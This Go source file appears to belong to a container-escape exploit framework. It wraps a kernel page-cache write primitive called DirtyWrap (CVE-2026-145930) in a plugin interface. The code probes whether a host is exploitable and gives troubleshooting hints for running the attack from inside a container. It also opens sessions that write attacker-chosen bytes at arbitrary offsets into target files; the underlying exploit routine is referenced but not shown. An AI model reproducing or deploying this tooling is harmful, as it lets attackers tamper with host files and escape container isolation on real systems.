package dirtywrap

import (
	"context"
	"strings"
	"time"

	"page-cache-container-escape/internal/core"
)

// Primitive adapts DirtyWrap (CVE-2026-145930) to the core.Primitive SPI.
type Primitive struct{}

func New() *Primitive { return &Primitive{} }

func (p *Primitive) Name() string { return "dirtywrap" }

func (p *Primitive) Capabilities() core.Capabilities {
	return core.Capabilities{
		Deterministic: true,
		Routes:        []string{"kTLS deterministic", "kTLS race"},
		Requires:      []string{"tls module"},
		MinChunkSize:  1,
		MaxChunkSize:  4096,
	}
}

func (p *Primitive) Probe(ctx context.Context) (*core.ProbeResult, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	timeout := ProbeTimeout
	if deadline, ok := ctx.Deadline(); ok {
		if remaining := time.Until(deadline); remaining < timeout {
			timeout = remaining
		}
		if timeout <= 0 {
			timeout = time.Millisecond
		}
	}
	info, err := ProbeWithTimeout(timeout)
	res := &core.ProbeResult{
		Name:     p.Name(),
		Route:    info.Route,
		Duration: info.Duration,
	}
	if err != nil {
		res.Status = "unavailable"
		res.Cause, res.Hint = classifyProbeError(err)
		res.RawError = err.Error()
		return res, nil
	}
	res.Status = "available"
	res.Evidence = "temporary file page-cache write verified"
	return res, nil
}

func classifyProbeError(err error) (cause, hint string) {
	msg := strings.ToLower(err.Error())
	switch {
	case strings.Contains(msg, "did not land"):
		return "page-cache write did not land within timeout", "kernel may be patched or the tls module is unavailable"
	case strings.Contains(msg, "attach ktls") || strings.Contains(msg, "enable ktls") || strings.Contains(msg, "tls module"):
		return "kTLS unavailable", "the tls module must be loaded on the host before trying from a container"
	case strings.Contains(msg, "loopback") || strings.Contains(msg, "create tcp socket") || strings.Contains(msg, "socketpair") || strings.Contains(msg, "pipe"):
		return "DirtyWrap socket setup failed", "check seccomp or network namespace restrictions"
	case strings.Contains(msg, "create probe file") || strings.Contains(msg, "open target"):
		return "temporary probe file could not be created", "ensure the container has a writable temporary directory"
	default:
		return "DirtyWrap probe failed", "see diagnostics for the underlying error"
	}
}

func (p *Primitive) OpenWrite(ctx context.Context, target core.WriteTarget) (core.WriteSession, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	return &writeSession{path: target.Path}, nil
}

type writeSession struct {
	path string
}

func (s *writeSession) WriteAt(ctx context.Context, offset int64, data []byte) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	_, err := WriteResultWithOptions(s.path, offset, data, Options{})
	return err
}

func (s *writeSession) Close() error { return nil }
